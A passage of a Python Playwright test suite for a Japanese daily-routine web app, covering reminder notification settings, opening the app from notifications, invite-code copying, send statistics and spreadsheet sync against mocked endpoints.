        """段 6・7 の手助け（D-177）：作った招待コードの案内文をコピーできる。送信の記録（予約時刻との差・Cron の経過時間）を見られる"""
        owner = json.dumps(json.dumps({**self.DEVICE, "role": "owner", "weekly": True}))
        stats = {"count": 12, "sent": 11, "retry": 0, "dropped": 1, "lagSec": {"median": 8, "max": 41, "min": -20},
                 "since": 1, "cron": {"last": {"at": 1, "ms": 120, "n": 2}, "max": {"at": 1, "ms": 340, "n": 5}}, "queued": 4, "earlySec": 30}
        state = {"stats": {"count": 0, "sent": 0, "retry": 0, "dropped": 0, "lagSec": {"median": None, "max": None, "min": None}, "since": None, "cron": None, "queued": 0, "earlySec": 30}}
        def respond(h, p, b):
            if p == "admin/invite":
                return 200, {"ok": True, "code": "K7QM-3WZP-H2RA", "role": "member", "weekly": False, "note": None, "expiresAt": 1763251200000}
            if p == "admin/stats":
                return 200, state["stats"]
            return None
        page, calls = self.v2_voice_page(respond=respond)
        page.evaluate(f"localStorage.setItem('push.device', {owner})")
        page.goto(self.base + "index.html?mode=standalone#system")
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.evaluate("window.copied = []; Object.defineProperty(navigator, 'clipboard', { value: { writeText: async (t) => { window.copied.push(t); } } })")
        self.assertTrue(page.is_hidden("#invite-copy"))
        page.click("#invite-make")
        page.wait_for_selector("#invite-copy", state="visible", timeout=3_000)
        page.click("#invite-copy")
        self.wait_for(page, lambda: page.evaluate("window.copied.length") == 1)
        text = page.evaluate("window.copied[0]")
        self.assertIn("K7QM-3WZP-H2RA", text)
        self.assertIn(self.base, text)  # アプリの場所（index.html は付けない）
        self.assertNotIn("index.html", text)
        for part in ("ホーム画面に追加", "「ウェブアプリとして開く」をオン", "「許可」を選ぶ", "アプリを削除すると消えます", "「引っ越し」で書き出してください"):
            self.assertIn(part, text)
        self.assertIn("案内文をコピーしました", page.text_content("#invite-status"))
        # 記録がまだない
        page.click("#stats-load")
        page.wait_for_selector("#send-stats p", timeout=3_000)
        self.assertEqual(page.text_content("#send-stats"), "送信の記録はまだありません。")
        state["stats"] = stats
        page.click("#stats-load")
        self.wait_for(page, lambda: "直近 12 件" in page.text_content("#send-stats"))
        lines = page.eval_on_selector_all("#send-stats p", "els => els.map(e => e.textContent)")
        self.assertEqual(lines, ["直近 12 件：送信 11・再送待ち 0・送信不可 1",
                                 "予約時刻との差：中央値 +8 秒、最大 +41 秒、最小 -20 秒",
                                 "Cron 1回の経過時間：直近 120 ms（2 件）、7日間の最大 340 ms（5 件）",
                                 "送信待ちの予約：4 件"])

    CALLS_BEFORE = {"wake": "off", "breakfast": "late", "work_start": "off", "lunch": "late", "work_end": "off", "dinner": "late", "bath": "off", "sleep": "on"}
    CALLS_NORMAL = {**CALLS_BEFORE, "wake": "on"}

    # 項目ごとの声掛けのセリフは本物のセリフ集で確かめる（セリフのない項目は予約しないので）
    REAL_LINES = {"**/data/dialogue.json": lambda r: r.fulfill(path=str(APP_DIR / "data" / "dialogue.json"))}

    def call_plan(self, page):
        return page.evaluate("Object.fromEntries(Object.entries(Voice.plan(new Date())).map(([k, v]) => [k, [new Date(v.at).toTimeString().slice(0, 5), v.body]]))")

    def call_modes(self, page):
        return json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["callModes"]

    def pick_call(self, page, item, mode):
        page.click(f"#call-list li[data-id={item}] button")
        page.click(f"#call-pick [data-call={mode}]")
        page.wait_for_selector("#call-dialog", state="hidden")

    def test_night_call_names_what_is_left(self):
        """就寝1時間前（D-241）：まだ記録のないものの名前が、通知の本文にも、通知から開いたホームにも入る。呼び方は話し方で違う。
        開くまでに記録したものは、ホームの文から外す。全部済んでいれば、ふつうに開く"""
        with open(APP_DIR / "data" / "dialogue.json", encoding="utf-8") as fp:
            real = {c["id"]: c for c in json.load(fp)["night_check"]["conditions"]}
        words = {"client": ("lines", "夕食", "入浴"), "friend": ("lines_friend", "晩飯", "風呂"), "sweet": ("lines_sweet", "晩飯", "風呂")}
        text = lambda: page.text_content("#bubble-text")
        for tone, (field, dinner, bath) in words.items():
            some = lambda items: [t.replace("{items}", items) for t in real["some_left"][field]]
            page = self.clock_page(21, 0, routes=self.REAL_LINES, init_script="localStorage.setItem('db.prefs', JSON.stringify({ tone: '%s' }));" % tone)
            night = lambda: page.evaluate("(Voice.plan(new Date())['night:2026-11-09'] || null)")
            record = lambda *ids: page.evaluate("(ids) => { localStorage.removeItem('db.records'); for (const id of ids) Records.set(id); }", list(ids))
            self.assertIn(night()["body"], real["many_left"][field])
            for done, items in [((), None), (("dinner",), bath + "と歯磨き"), (("bath",), dinner + "と歯磨き"), (("brush",), dinner + "と" + bath),
                                (("bath", "brush"), dinner), (("dinner", "brush"), bath), (("dinner", "bath"), "歯磨き")]:
                record(*done)
                n = night()
                self.assertIn(n["body"], some(items) if items else real["many_left"][field])
                self.assertNotIn("{", n["body"])
                page.evaluate("(url) => applyOpenParams(new URL(url).searchParams)", n["url"])
                self.assertEqual(text(), n["body"])  # 通知と同じ文
            record("dinner", "bath", "brush")
            self.assertIsNone(night())
            # 通知のあとに記録してから開く
            record("dinner")
            url = night()["url"]
            page.evaluate("(url) => { Records.set('bath'); applyOpenParams(new URL(url).searchParams); }", url)
            self.assertIn(text(), some("歯磨き"))
            record()
            url = night()["url"]
            page.evaluate("(url) => { Records.set('bath'); applyOpenParams(new URL(url).searchParams); }", url)
            self.assertIn(text(), some(dinner + "と歯磨き"))
            page.evaluate("(url) => { Records.set('dinner'); Records.set('brush'); applyOpenParams(new URL(url).searchParams); }", url)
            self.assertNotIn(text(), some("") + some("歯磨き") + real["many_left"][field])
            # 前の版で予約した通知（items がない）は、今の記録から名前を入れる
            record("dinner")
            page.evaluate("applyOpenParams(new URLSearchParams('source=webpush&trigger=night_check.some_left&line=0&h=zzz'))")
            self.assertIn(text(), some(bath + "と歯磨き"))
        # URL から開いたあと、名前の印は残さない
        page.goto(self.base + "index.html?mode=standalone&source=webpush&trigger=night_check.some_left&line=0&items=bath,brush")
        page.wait_for_function("dialogue !== null")
        self.assertIn(text(), some("風呂と歯磨き"))
        self.assertNotIn("items=", page.url)

    def test_call_modes_per_item(self):
        """「項目ごとに選ぶ」（D-098・D-213）：閉じていて、開くと毎日の時刻の8項目が1行ずつ。押した項目だけ ちょうど／30分後／なし を選ぶ。
        どの項目にもセリフがあり、選んだとおりの時刻に予約する。記録したら送らない"""
        page = self.clock_page(6, 0, "#set-calls", routes=self.REAL_LINES)
        self.assertTrue(page.is_hidden("#call-list"))
        self.assertEqual(page.get_attribute("#call-each", "aria-expanded"), "false")
        page.click("#call-each")
        self.assertEqual([page.is_visible("#call-list"), page.get_attribute("#call-each", "aria-expanded")], [True, "true"])
        rows = page.eval_on_selector_all("#call-list li", "els => els.map((li) => [li.dataset.id, li.querySelector('.call-value').textContent])")
        self.assertEqual(rows, [["wake", "なし"], ["breakfast", "30分後"], ["work_start", "なし"], ["lunch", "30分後"],
                                ["work_end", "なし"], ["dinner", "30分後"], ["bath", "なし"], ["sleep", "ちょうど"]])
        before = self.call_plan(page)
        self.assertEqual(sorted(before), ["meal:2026-11-09:breakfast", "meal:2026-11-09:dinner", "meal:2026-11-09:lunch", "night:2026-11-09", "sleep:2026-11-09"])
        self.assertEqual([before["meal:2026-11-09:breakfast"][0], before["sleep:2026-11-09"][0]], ["08:00", "23:30"])
        # 選ぶ画面：実際に声が掛かる時刻を書き、今の選び方に印
        page.click("#call-list li[data-id=lunch] button")
        self.assertEqual(page.text_content("#call-heading"), "昼食の声掛け")
        self.assertEqual(page.eval_on_selector_all("#call-pick small", "els => els.map((e) => e.textContent)"),
                         ["12:00 になったら", "12:30 になっても記録がなければ", "声をかけません"])
        self.assertEqual(page.eval_on_selector_all("#call-pick [aria-pressed=true]", "els => els.map((e) => e.dataset.call)"), ["late"])
        page.click("#call-close")
        self.assertEqual(self.call_modes(page), self.CALLS_BEFORE)  # 閉じるだけなら変わらない
        # 起床をちょうどに・朝食をちょうどに・入浴と就寝を30分後に・夕食をなしに
        for item, mode in (("wake", "on"), ("breakfast", "on"), ("bath", "late"), ("sleep", "late"), ("dinner", "off")):
            self.pick_call(page, item, mode)
        self.assertEqual(self.call_modes(page), {**self.CALLS_BEFORE, "wake": "on", "breakfast": "on", "bath": "late", "sleep": "late", "dinner": "off"})
        self.assertEqual(page.evaluate("document.activeElement.closest('li').dataset.id"), "dinner")  # 押した行に戻る
        got = self.call_plan(page)
        self.assertEqual({k: v[0] for k, v in got.items() if not k.startswith("night")},
                         {"call:2026-11-09:wake": "07:00", "meal:2026-11-09:breakfast": "07:30", "meal:2026-11-09:lunch": "12:30",
                          "call:2026-11-09:bath": "23:00", "sleep:2026-11-09": "00:00"})
        lines = page.evaluate("[candidates('call_on_time.wake'), candidates('call_on_time.breakfast'), candidates('call_late.bath'), candidates('call_late.sleep')]")
        for key, own in zip(("call:2026-11-09:wake", "meal:2026-11-09:breakfast", "call:2026-11-09:bath", "sleep:2026-11-09"), lines):
            self.assertIn(got[key][1].split("\n押すと")[0], own)
            self.assertEqual(got[key][1].endswith("\n押すと起床を記録"), key == "call:2026-11-09:wake")  # 本文の下の行は、起床の通知だけ（D-245・D-256）
            self.assertEqual("押すと" in got[key][1].split("\n")[-1], key == "call:2026-11-09:wake")
        sizes = page.eval_on_selector_all("#call-options button", "els => els.map((b) => b.getBoundingClientRect().height)")
        self.assertTrue(all(h >= 44 for h in sizes), sizes)
        # 起床を記録したら送らない
        page.evaluate("location.hash = '#home'")
        page.click(".act[data-record=wake]")
        self.assertNotIn("call:2026-11-09:wake", self.call_plan(page))

    def test_call_levels(self):
        """声掛けの量（D-213）：ひかえめ・ふつう・しっかりから選ぶ。選ぶと8項目がまとめて変わり、1つでも変えると「項目ごと」になる。
        どの量でも、予約する項目には必ずセリフがある（選んだのに届かないことがないように）"""
        page = self.clock_page(5, 0, "#set-calls", routes=self.REAL_LINES, init_script="if (!localStorage.getItem('db.prefs')) localStorage.setItem('db.prefs', %s);" % json.dumps(json.dumps({"callModes": self.CALLS_NORMAL})))
        pressed = lambda: page.eval_on_selector_all("#call-levels [aria-pressed=true]", "els => els.map((b) => b.textContent)")
        note = lambda: page.text_content("#call-level-note")
        calls = lambda: sorted(k.replace("2026-11-09", "").strip(":").replace("::", ":") for k in self.call_plan(page) if not k.startswith("night"))
        self.assertEqual(pressed(), ["ふつう"])  # 起床＝ちょうど・食事＝30分後・就寝＝ちょうど は「ふつう」
        self.assertEqual(note(), "起床と就寝は、時刻になったら声をかけます。食事は、30分過ぎても記録がなければ声をかけます。")
        self.assertEqual(calls(), ["call:wake", "meal:breakfast", "meal:dinner", "meal:lunch", "sleep"])
        page.click("#call-levels [data-level=low]")
        self.assertEqual([pressed(), calls()], [["ひかえめ"], ["call:wake", "sleep"]])  # 起床と就寝だけ（D-225）
        self.assertEqual(note(), "起床と就寝の時刻になったら声をかけます。")
        self.assertFalse([k for k in self.call_plan(page) if k.startswith("night")])  # 就寝の1時間前の確認も送らない
        page.click("#call-levels [data-level=high]")
        self.assertEqual([pressed(), calls()], [["しっかり"], ["call:bath", "call:wake", "call:work_end", "call:work_start", "meal:breakfast", "meal:dinner", "meal:lunch", "sleep"]])
        self.assertEqual(note(), "「ふつう」に加えて、仕事開始・仕事終わり・入浴も時刻になったら声をかけます。")
        page.click("#call-each")
        self.pick_call(page, "bath", "off")
        self.assertEqual([pressed(), note()], [[], "今は項目ごとの設定です。上の3つから選ぶと、その内容に変わります。"])
        page.click("#call-levels [data-level=normal]")
        self.assertEqual([pressed(), self.call_modes(page)], [["ふつう"], self.CALLS_NORMAL])
        page.reload()
        page.wait_for_function("dialogue !== null", timeout=3_000)
        self.assertEqual(pressed(), ["ふつう"])  # 覚えている
        # 全体をオフにすると、量を選ぶ所は出ず、何も予約しない。オンに戻すと前の量のまま
        page.click("#pref-voice")
        self.assertEqual([page.is_hidden("#call-options"), self.call_plan(page)], [True, {}])
        page.click("#pref-voice")
        self.assertEqual([page.is_visible("#call-options"), pressed()], [True, ["ふつう"]])
        # どの項目・どの選び方・どの話し方でも、送る文がある
        missing = page.evaluate("""() => { const out = []; for (const tone of ['client', 'friend', 'sweet']) for (const [id] of ROUTINE_ITEMS) for (const mode of ['on', 'late']) {
          const meal = ['breakfast', 'lunch', 'dinner'].includes(id);
          const key = meal && mode === 'late' ? 'midday_check.meal_overdue' : id === 'sleep' && mode === 'on' ? 'before_sleep.default' : `call_${mode === 'on' ? 'on_time' : 'late'}.${id}`;
          if (!candidates(key, tone)) out.push(`${tone} ${key}`); } return out; }""")
        self.assertEqual(missing, [])

    def test_call_level_keeps_existing_devices_and_starts_new_ones_at_normal(self):
        """前から使っていて声掛けを選んだことのない端末は、今までの届き方のまま（起床の通知を勝手に足さない）。
        初期設定を終えた新しい端末は「ふつう」から（D-213）"""
        page = self.clock_page(5, 0, "#set-calls", routes=self.REAL_LINES)
        self.assertEqual(self.call_modes(page), self.CALLS_BEFORE)
        self.assertNotIn("call:2026-11-09:wake", self.call_plan(page))
        self.assertEqual(page.text_content("#call-level-note"), "今は項目ごとの設定です。上の3つから選ぶと、その内容に変わります。")
        new = self.new_page(permissions=["notifications"])
        new.goto(self.base + "index.html?mode=standalone")
        self.assertIsNone(new.evaluate("(JSON.parse(localStorage.getItem('db.prefs')) || {}).callModes || null"))
        new.evaluate("localStorage.setItem('push.device', JSON.stringify({ id: 'a', secret: 'b', role: 'member' }))")  # 招待コードの画面を通り抜ける
        for _ in range(7):  # 最後に「曜日で時刻が変わる日」（D-251）
            new.click("#setup-start")
        new.wait_for_function("document.body.dataset.state === 'ready'", timeout=15_000)
        self.assertEqual(self.call_modes(new), self.CALLS_NORMAL)
        new.reload()
        self.assertEqual(self.call_modes(new), self.CALLS_NORMAL)  # 次に開いても「ふつう」のまま

    def test_call_levels_without_daytime_and_with_holiday_times(self):
        """日中の過ごし方が「なし」なら、仕事の項目も説明も出さない。平日と休日で時刻が違えば両方を書く"""
        prefs = {"daytime": "none", "callModes": self.CALLS_NORMAL}
        wd = {"sleep": {"start": "23:00", "min": 450}, "breakfast": {"start": "07:00", "min": 30}, "work": None, "lunch": {"start": "12:00", "min": 30}, "dinner": {"start": "19:00", "min": 30}, "bath": {"start": "21:00", "min": 30}}
        routine = {"weekday": wd, "holiday": {**wd, "sleep": {"start": "00:00", "min": 540}, "lunch": None}, "holidays": [0, 6], "publicHolidays": True, "breaks": [], "days": {}}
        init = "".join("if (!localStorage.getItem('%s')) localStorage.setItem('%s', %s);" % (k, k, json.dumps(json.dumps(v))) for k, v in (("db.prefs", prefs), ("db.routine", routine), ("db.meta", {"schema": 6})))
        page = self.clock_page(10, 0, "#set-calls", size=(375, 667), safe=(20, 0), init_script=init)
        self.assertEqual(page.text_content("#call-levels [aria-pressed=true]"), "ふつう")
        page.click("#call-levels [data-level=high]")
        self.assertEqual(page.text_content("#call-level-note"), "「ふつう」に加えて、入浴も時刻になったら声をかけます。")
        page.click("#call-each")
        self.assertEqual(page.eval_on_selector_all("#call-list li", "els => els.map((li) => li.dataset.id)"), ["wake", "breakfast", "lunch", "dinner", "bath", "sleep"])
        for item, first in (("wake", "平日 06:30・休日 09:00 になったら"), ("lunch", "平日 12:00 になったら"), ("bath", "21:00 になったら"), ("sleep", "翌朝が平日 23:00・休日 00:00 になったら")):
            page.click(f"#call-list li[data-id={item}] button")
            self.assertEqual(page.text_content("#call-pick small"), first)
            self.assertLessEqual(page.evaluate("document.getElementById('call-dialog').scrollWidth"), 375)
            page.click("#call-close")

    def test_call_modes_fit_small_screen(self):
        page = self.clock_page(10, 0, "#set-calls", size=(375, 667), safe=(20, 0))
        page.click("#call-each")
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)
        rows = page.eval_on_selector_all("#call-list li, #call-levels button", "els => els.map((li) => li.scrollWidth <= li.clientWidth)")
        self.assertTrue(len(rows) == 11 and all(rows), rows)

    def test_tap_notification_records_now(self):
        """URL に record が付いた通知（起床。前の版が出したほかの項目も）を押して開くと、その項目を押した時刻で記録する（D-099・D-256）。取り消せる。開き直しても記録し直さない。別の日の通知では記録しない"""
        q = "index.html?mode=standalone&source=webpush&trigger=midday_check.meal_overdue&line=0&record=lunch&day=%s"
        page = self.clock_page(12, 40)
        page.goto(self.base + q % "2026-11-09")
        page.wait_for_function("dialogue !== null")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.records') || '{}')['2026-11-09']?.lunch", timeout=3_000)
        rec = json.loads(page.evaluate("localStorage.getItem('db.records')"))["2026-11-09"]["lunch"]
        self.assertEqual(rec["time"], "12:40")
        self.assertIn(self.bubble(page), self.lines_of("record_done", "lunch"))  # 記録の反応のセリフ
        self.assertIn("「昼食」を記録しました", page.text_content("#toast"))
        self.assertNotIn("record=", page.url)
        page.reload()
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(300)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.records')"))["2026-11-09"]["lunch"]["time"], "12:40")
        # 取り消す
        page.goto(self.base + q % "2026-11-09")
        page.wait_for_function("dialogue !== null")
        page.wait_for_selector("#toast .undo", state="visible", timeout=3_000)  # 記録済み：取り消しを出し直す
        page.click("#toast .undo")
        self.assertNotIn("lunch", json.loads(page.evaluate("localStorage.getItem('db.records')") or "{}").get("2026-11-09", {}))
        # 前の日の通知を押した：記録しない（セリフは出す）
        page.goto(self.base + q % "2026-11-08")
        page.wait_for_function("dialogue !== null")
        page.wait_for_timeout(300)
        self.assertNotIn("lunch", json.loads(page.evaluate("localStorage.getItem('db.records')") or "{}").get("2026-11-09", {}))
        self.assertIn(self.bubble(page), self.lines_of("midday_check", "meal_overdue"))
        # 休憩の通知は押すたびに記録（何度でも記録できる項目）
        page.goto(self.base + "index.html?mode=standalone&source=webpush&trigger=midday_check.break_overdue&line=0&record=break&day=2026-11-09")
        page.wait_for_function("dialogue !== null")
        page.wait_for_function("JSON.parse(localStorage.getItem('db.records') || '{}')['2026-11-09']?.break", timeout=3_000)

    def open_act(self, page, id, day="2026-11-09", trigger="midday_check.meal_overdue"):
        page.goto(self.base + f"index.html?mode=standalone&source=webpush&trigger={trigger}&line=0&act={id}&day={day}")
        page.wait_for_function("dialogue !== null")
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)

    def test_tap_notification_only_opens_and_marks_button(self):
        """起床のほかの通知（D-256）：記録せずに開き、通知と同じセリフを出して、その項目の記録ボタンを主ボタンにする。記録したら、いつもの主ボタンに戻る"""
        page = self.clock_page(12, 40)
        recs = lambda: (json.loads(page.evaluate("localStorage.getItem('db.records')") or "{}")).get("2026-11-09", {})
        dock = lambda: page.eval_on_selector_all(".act", "els => els.map((e) => e.dataset.record)")
        self.assertEqual(self.primaries(page), ["work_start"])  # いつもは、その時間帯でいちばん早い未記録のもの
        self.open_act(page, "lunch")
        self.assertEqual((recs(), self.primaries(page), page.is_visible("#toast")), ({}, ["lunch"], False))
        self.assertIn(self.bubble(page), self.lines_of("midday_check", "meal_overdue"))
        self.assertTrue(page.evaluate("document.body.classList.contains('from-notification')"))
        self.assertNotIn("act=", page.url)
        r = page.evaluate(self.ACCENT_SCAN, [".nameplate"])
        self.assertEqual((len(r["bg"]), r["borderBad"]), (1, []))  # 金の塗りは1つのまま（CR-C02）
        page.click(".act.primary")
        self.assertEqual((recs()["lunch"]["time"], self.primaries(page)), ("12:40", ["work_start"]))
        self.assertIn(self.bubble(page), self.lines_of("record_done", "lunch"))
        # もう記録した項目の通知：促すセリフは出さず、いつもの一言
        self.open_act(page, "lunch")
        self.assertNotIn(self.bubble(page), self.lines_of("midday_check", "meal_overdue"))
        self.assertEqual((recs()["lunch"]["time"], self.primaries(page), page.is_visible("#toast")), ("12:40", ["work_start"], False))
        page.evaluate("Records.unset('lunch'); Records.skip('lunch', true)")  # 「今日はなし」も同じ
        self.open_act(page, "lunch")
        self.assertNotIn(self.bubble(page), self.lines_of("midday_check", "meal_overdue"))
        self.assertNotIn("lunch", dock())
        page.evaluate("Records.skip('lunch', false)")
        # 前の日の通知：セリフは出すが、今日の記録ボタンは目立たせない
        self.open_act(page, "lunch", day="2026-11-08")
        self.assertIn(self.bubble(page), self.lines_of("midday_check", "meal_overdue"))
        self.assertEqual(self.primaries(page), ["work_start"])
        # 記録ボタンの時間帯を過ぎてから押しても、そのボタンを出す（3つまでのまま）
        page = self.clock_page(21, 30)
        self.assertNotIn("lunch", dock())
        self.open_act(page, "lunch")
        self.assertEqual((self.primaries(page), "lunch" in dock(), len(dock()) <= 3), (["lunch"], True, True))
        self.hide_and_return(page, 11 * 60 * 1000)  # 10分以上裏に置いたら、いつものボタンに戻る
        self.assertNotIn("lunch", dock())
        self.assertEqual(len(self.primaries(page)), 1)

    def test_act_notification_moves_open_app_to_home(self):
        """別の画面を開いたままのアプリに通知の URL が渡ったとき（sw.js の open-url）も、ホームに移ってボタンを目立たせる（D-256）"""
        page = self.clock_page(12, 40, "#tasks")
        page.wait_for_function("dialogue !== null")
        page.evaluate("""navigator.serviceWorker.dispatchEvent(new MessageEvent('message', { data: {
          type: 'open-url', url: location.origin + '/index.html?source=webpush&trigger=midday_check.meal_overdue&line=0&act=lunch&day=2026-11-09' } }))""")
        page.wait_for_function("document.body.classList.contains('from-notification')", timeout=3_000)
        self.assertEqual((page.evaluate("location.hash"), self.primaries(page)), ("#home", ["lunch"]))
        page.wait_for_timeout(200)
        self.assertIn(self.bubble(page), self.lines_of("midday_check", "meal_overdue"))

    def test_voice_updates_when_recording(self):
        page, calls = self.voice_page(10, 0)
        self.wait_calls(page, calls, 4)
        page.evaluate("location.hash = '#home'")
        page.click(".act[data-record=work_start]")  # 仕事開始：休憩の90分後の通知はもう予約しない（D-194）
        page.clock.run_for(1000)
        page.wait_for_timeout(500)
        self.assertEqual(len(calls), 4)
        self.assertNotIn("break:2026-11-09", self.voice_keys(calls))
        page.click("#records-more")
        page.click("#records-list .sheet-row[data-record=lunch] button:text-is('記録')")  # 昼食を記録 → 取り消す
        page.click("#records-list .sheet-row[data-record=dinner] button:text-is('今日はなし')")  # 夕食はなし → 取り消す・夜の数が減る
        page.click("#records-list .sheet-row[data-record=break] button:text-is('記録')")  # 休憩の記録はそのまま使える（通知は増えない）
        page.clock.run_for(1000)
        self.wait_calls(page, calls, 7)
        later = calls[4:]
        self.assertEqual(self.voice_keys(later, "cancel"), ["meal:2026-11-09:dinner", "meal:2026-11-09:lunch"])
        self.assertEqual(self.voice_keys(later), ["night:2026-11-09"])
        self.assertEqual(self.notice(page, "night:2026-11-09")["body"], "あと少し残ってるが、無理にやらなくてもいい。")  # 入浴・歯磨きの2つ
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.records')"))["2026-11-09"]["break"]), 1)
        # 声掛けをオフ → 全部取り消す
        page.click("#records-sheet-close")
        page.evaluate("location.hash = '#set-calls'")
        page.click("#pref-voice")
        page.clock.run_for(1000)
        self.wait_calls(page, calls, 9)
        self.assertEqual(self.voice_keys(calls[7:], "cancel"), ["night:2026-11-09", "sleep:2026-11-09"])

    def test_voice_cancels_old_break_reservation(self):
        """前の版で予約した休憩の通知（break:日付）は、次のすり合わせで取り消す（D-194）"""
        page, calls = self.voice_page(10, 0)
        self.wait_calls(page, calls, 4)
        page.evaluate("""() => { const n = JSON.parse(localStorage.getItem('db.notify') || '{}');
          n['break:2026-11-09'] = { at: Date.now() + 3600000, body: 'x', w: 1 }; localStorage.setItem('db.notify', JSON.stringify(n)); Voice.sync(); }""")
        self.wait_calls(page, calls, 5)
        self.assertEqual(self.voice_keys(calls[4:], "cancel"), ["break:2026-11-09"])
        self.assertNotIn("break:2026-11-09", json.loads(page.evaluate("localStorage.getItem('db.notify')")))

    def test_voice_retries_after_network_failure(self):
        calls, down = [], {"on": True}
        def handler(route):
            req = route.request
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=self.CORS)
                return
            path = req.url.split("/api/", 1)[1]
            if path == "status":
                route.fulfill(status=200, content_type="application/json", headers=self.CORS, body='{"subscribed":true,"queue":[]}')
                return
            calls.append(path)
            if down["on"]:
                route.abort()
            else:
                route.fulfill(status=200, content_type="application/json", headers=self.CORS, body='{"ok":true,"subscribed":true}')
        page = self.routed_timer_page(calls, handler=handler, hour=10, voice=True)
        self.wait_calls(page, calls, 1)
        page.wait_for_timeout(300)
        self.assertEqual(len(calls), 1)  # 1つ目で通信できなければ、そこでやめる
        self.assertEqual(page.evaluate("localStorage.getItem('db.notify')"), None)
        down["on"] = False
        self.hide_and_return(page, 1000)
        page.clock.run_for(1000)
        self.wait_calls(page, calls, 5)
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.notify')"))), 4)

    def test_voice_not_sent_without_token_or_after_sleep(self):
        page = self.clock_page(10, 0)  # 合言葉なし
        page.wait_for_timeout(1200)
        self.assertIsNone(page.evaluate("localStorage.getItem('db.notify')"))
        self.assertEqual(page.evaluate("Object.keys(Voice.plan())").__len__(), 4)
        page = self.clock_page(23, 50)  # 就寝の予定を過ぎた
        self.assertEqual(page.evaluate("Object.keys(Voice.plan())"), [])

    # ---------- スプレッドシートへの控え（D-050） ----------
    GAS = "https://script.google.com/macros/s/fake/exec"

    def sync_page(self, hour=10, configured=True, fail=None, events=None, reads=None, day=9, writes=None, minute=0, voice=False, local_events=None):
        posts = []
        def handler(route):
            req = route.request
            if req.method == "OPTIONS":  # 事前確認は起きないはず（Content-Type を付けない）
                posts.append(("OPTIONS", None))
                route.fulfill(status=204)
                return
            body = json.loads(req.post_data)
            if body.get("action") == "events":  # カレンダーを読む（D-053）。送る呼び出しとは別に数える
                if reads is not None:
                    reads.append(body)
                if fail and fail["on"]:
                    route.abort()
                    return
                route.fulfill(status=200, content_type="application/json", headers={"Access-Control-Allow-Origin": "*"},
                              body=json.dumps({"ok": True, "events": events if events is not None else []}))
                return
            if body.get("action") in ("add", "update", "remove"):  # 予定を足す・直す・消す（D-054）
                if writes is not None:
                    writes.append(body)
                if fail and fail["on"]:
                    route.abort()
                    return
                if events is not None and body["action"] == "add":
                    events.append({"id": "new%d" % len(writes or []), "calendarId": "me", "title": body["title"], "start": body["start"], "end": body["end"], "allDay": body["allDay"], "editable": True})
                elif events is not None and body["action"] == "update":
                    for e in events:
                        if e.get("id") == body["id"]:
                            e.update(title=body["title"], start=body["start"], end=body["end"], allDay=body["allDay"])
                elif events is not None:
                    events[:] = [e for e in events if e.get("id") != body["id"]]
                route.fulfill(status=200, content_type="application/json", headers={"Access-Control-Allow-Origin": "*"}, body='{"ok":true}')
                return
            posts.append((req.headers.get("content-type", ""), body))
            if fail and fail["on"]:
                route.abort()
            else:
                route.fulfill(status=200, content_type="application/json", headers={"Access-Control-Allow-Origin": "*"}, body='{"ok":true}')
        init = "" if voice else "localStorage.setItem('db.prefs', JSON.stringify({ voice: false }));"
        if local_events is not None:  # アプリの予定（db.events。D-165）
            init += "localStorage.setItem('db.events', %s);" % json.dumps(json.dumps(local_events))
        if voice:
            init += "localStorage.setItem('push.device', JSON.stringify({ id: 'tok', secret: '123' }));"
        if configured:
            init += "if (!localStorage.getItem('db.sync')) localStorage.setItem('db.sync', JSON.stringify({ url: %s, token: 'sync-secret' }));" % json.dumps(self.GAS)
        ctx = self.browser.new_context(permissions=["notifications"], viewport={"width": 393, "height": 852})
        self.addCleanup(ctx.close)
        ctx.add_init_script(READY)
        ctx.add_init_script(VISIBILITY)
        ctx.add_init_script(init)
        ctx.route(self.GAS, handler)
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        if voice:  # 声掛けの予約も送信サーバー（偽物）で受ける
            self.voice_calls = []
            def worker(route):
                req = route.request
                if req.method == "OPTIONS":
                    route.fulfill(status=204, headers=self.CORS)
                    return
                path = req.url.split("/api/", 1)[1]
                if path != "status":
                    self.voice_calls.append((path, json.loads(req.post_data) if req.post_data else None))
                route.fulfill(status=200, content_type="application/json", headers=self.CORS, body='{"ok":true,"subscribed":true,"queue":[]}')
            ctx.route(self.WORKER + "/**", worker)
        page.clock.install(time=datetime(2026, 11, day, hour, minute, 0))
        page.goto(self.base + "index.html?mode=standalone")
        page.wait_for_function("dialogue !== null", timeout=3_000)
        return page, posts

    def test_sync_sends_after_change_and_skips_same_data(self):
        page, posts = self.sync_page()
        page.click(".act[data-record=wake]")
        page.clock.run_for(6000)  # 5秒待ってまとめて送る
        page.wait_for_function("JSON.parse(localStorage.getItem('db.sync')).lastAt > 0", timeout=3_000)
        self.assertEqual(len(posts), 1)
        ctype, body = posts[0]
        self.assertNotIn("json", ctype)  # 単純な送信（事前確認なし）
        self.assertEqual(body["token"], "sync-secret")
        self.assertEqual(body["records"]["2026-11-09"], [{"kind": "wake", "label": "起きた", "time": "10:00", "n": 1, "state": "記録", "at": "2026-11-09 10:00"}])
        self.assertEqual(body["routine"][0][:3], ["平日", "07:00", "07:30"])
        self.assertEqual([t[0] for t in body["timers"]], ["作業", "休憩", "入浴", "歯磨き"])
        page.evaluate("location.hash = '#system'")
        self.assertIn("に送信しました", page.text_content("#sync-status"))
        # 1分以内の変更はまとめて、1分たってから送る
        page.evaluate("location.hash = '#home'")
        page.click(".act[data-record=breakfast]")
        page.clock.run_for(6000)
        self.assertEqual(len(posts), 1)
        page.clock.run_for(60_000)
        page.wait_for_timeout(300)
        self.assertEqual(len(posts), 2)
        self.assertEqual([r["kind"] for r in posts[1][1]["records"]["2026-11-09"]], ["wake", "breakfast"])

    def test_sync_payload_has_priority_and_subtasks(self):
        """スプレッドシートへ：タスクに優先度、ミニタスクは親の id と名前を添えて別に送る（D-070）"""
